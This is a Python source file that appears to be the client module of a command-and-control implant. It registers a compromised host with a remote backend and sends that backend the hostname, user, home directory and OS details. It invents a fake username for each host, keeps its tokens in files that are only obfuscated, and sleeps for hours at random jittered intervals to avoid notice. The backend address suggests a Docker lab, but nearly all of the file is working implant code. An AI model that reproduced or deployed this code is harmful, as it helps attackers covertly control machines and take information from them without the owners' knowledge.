from random import randrange
from time import sleep
import platform
import socket
import getpass
from pathlib import Path
import requests
import secrets
import string
from base64 import b64decode, b64encode
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
from faker import Faker


BACKEND_URL = "http://host.docker.internal:8000/api"
REGISTRATION_URL = BACKEND_URL + "/register/"
LOGIN_URL = BACKEND_URL + "/login/"
COMMAND_URL = BACKEND_URL + "/commands/"


HOST_PATH = Path.home()/"lc2"
HOST_PATH.mkdir(exist_ok=True, parents=True)

COMMAND_PATH = HOST_PATH/"commands"
RESPONSE_PATH = HOST_PATH/"responses"

COMMAND_PATH.mkdir(parents=True, exist_ok=True)
RESPONSE_PATH.mkdir(parents=True, exist_ok=True)


USERNAME_PATH = HOST_PATH/"username.txt"
PASSWORD_PATH = HOST_PATH/"password.txt"

PYTHON_EXECUTABLE = '/opt/venv/bin/python'

TOKEN_PATH = HOST_PATH/'token.txt'

faker = Faker()

def sleep_jitter():
    sleep_time = randrange(10)
    jitter = randrange(60)
    sleep(sleep_time*3600 + jitter)



def get_system_info():
    uname = platform.uname()

    return {
        "hostname": socket.gethostname(),
        "installation_user": getpass.getuser(),
        "home_user": str(Path.home()),

        "os": uname.system,
        "os_release": uname.release,
        "os_version": uname.version,
        "architecture": uname.machine,
    }

def register():
    try: 
        if get_username():
            return
    except: pass
    password = get_password()
    
    while True:
        try:
            username = faker.user_name()
            payload = {
                "username": username,
                "password": password,
                "computer": get_system_info()
            }
            response = requests.post(REGISTRATION_URL, json=payload)
            if response.status_code==204:
                break
        except:
            pass
        finally: sleep(10)

    write_encrypted_file(USERNAME_PATH, username)

def login():
    try:
        password = get_password()
        username = get_username()
        payload = {
            "username": username,
            "password": password
        }
        response = requests.post(LOGIN_URL, json=payload)
        data = response.json()
        write_encrypted_file(TOKEN_PATH, data['token'])
    except:
        raise ValueError("Authentication failed")

def get_headers():
    try:
        if not (token:=read_encrypted_file(TOKEN_PATH)):
            login()
            token =read_encrypted_file(TOKEN_PATH)
    except:
        pass
    finally:
        return {
            'Authorization': f"Token {token}"
        }


def get_username():
    try:
        return read_encrypted_file(USERNAME_PATH)
    except:
        raise ValueError("No username found")

def get_password(length=15):
    if password:=read_encrypted_file(PASSWORD_PATH):
        return password

    if length < 8:
        raise ValueError("Password length must be at least 8")

    categories = [
        string.digits,
        string.ascii_uppercase,
        string.ascii_lowercase,
        string.punctuation
    ]

    password = []

    for category in categories:
        password.extend(secrets.choice(category) for _ in range(2))

    alphabet = ''.join(categories)

    password.extend(
        secrets.choice(alphabet)
        for _ in range(length - 8)
    )

    secrets.SystemRandom().shuffle(password)
    password = ''.join(password)
    write_encrypted_file(PASSWORD_PATH, password)
    return password

def encrypt(cmd:str|bytes)->str:
    key = get_random_bytes(32)
    iv = get_random_bytes(16)

    cipher = AES.new(key, AES.MODE_CTR, nonce=b"", initial_value=int.from_bytes(iv, "big"))
    if type(cmd) == str:
        cmd = cmd.encode()
    ciphertext = cipher.encrypt(cmd)
    all_bytes = iv + key + ciphertext
    return b64encode(all_bytes).decode()


def decrypt(cmd: str, bin=False) -> str|bytes:
    decoded = b64decode(cmd)
    iv = decoded[:16]
    key = decoded[16:48]
    ciphertext = decoded[48:]
    cipher = AES.new(key, AES.MODE_CTR, nonce=b"", initial_value=int.from_bytes(iv, "big"))
    decrypted = cipher.decrypt(ciphertext)
    if not bin:
        decrypted = decrypted.decode()
    return decrypted


def read_encrypted_file(path:Path):
    if path.exists() and path.stat().st_size:
        with path.open() as f:
            try:
                encrypted = f.read()
                return decrypt(encrypted)
            except:
                path.unlink()

def write_encrypted_file(path:Path, content:str):
    if not len(content):
        raise ValueError("No content")
    with path.open('w') as f:
        f.write(encrypt(content))